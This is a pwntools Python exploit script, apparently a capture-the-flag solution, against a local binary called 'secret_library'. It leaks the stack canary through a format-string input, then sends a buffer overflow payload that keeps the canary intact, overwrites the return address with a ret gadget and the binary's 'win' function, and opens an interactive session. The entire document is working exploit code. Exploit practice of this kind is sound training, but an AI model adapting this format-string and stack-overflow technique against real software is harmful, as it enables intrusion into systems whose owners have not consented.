#!/usr/bin/env python3
from pwn import *

exe = context.binary = ELF("./secret_library", checksec=False)
context.gdb_binary = "pwndbg"
context.terminal = ["ptyxis", "--"]

p = process(exe.path)

#gdb.attach(p)

CANARY = 23
OFFSET_TO_CANARY = 144-8
OFFSET_TO_RIP = 144+8

p.recvuntil(b"guestbook: ")

p.send(f"%{CANARY}$lx")

p.recvuntil(b"Hello, ")
raw_data = p.recvline().strip()

canary = int(raw_data, 16)

log.info("Canary: " + hex(canary))

p.recvuntil(b"a review: ")

payload = flat(
    b"A"*OFFSET_TO_CANARY,
    p64(canary),
    b"B"*8,
    p64(0x000000000040101a),
    p64(exe.sym["win"])
)

p.send(payload)

p.interactive()
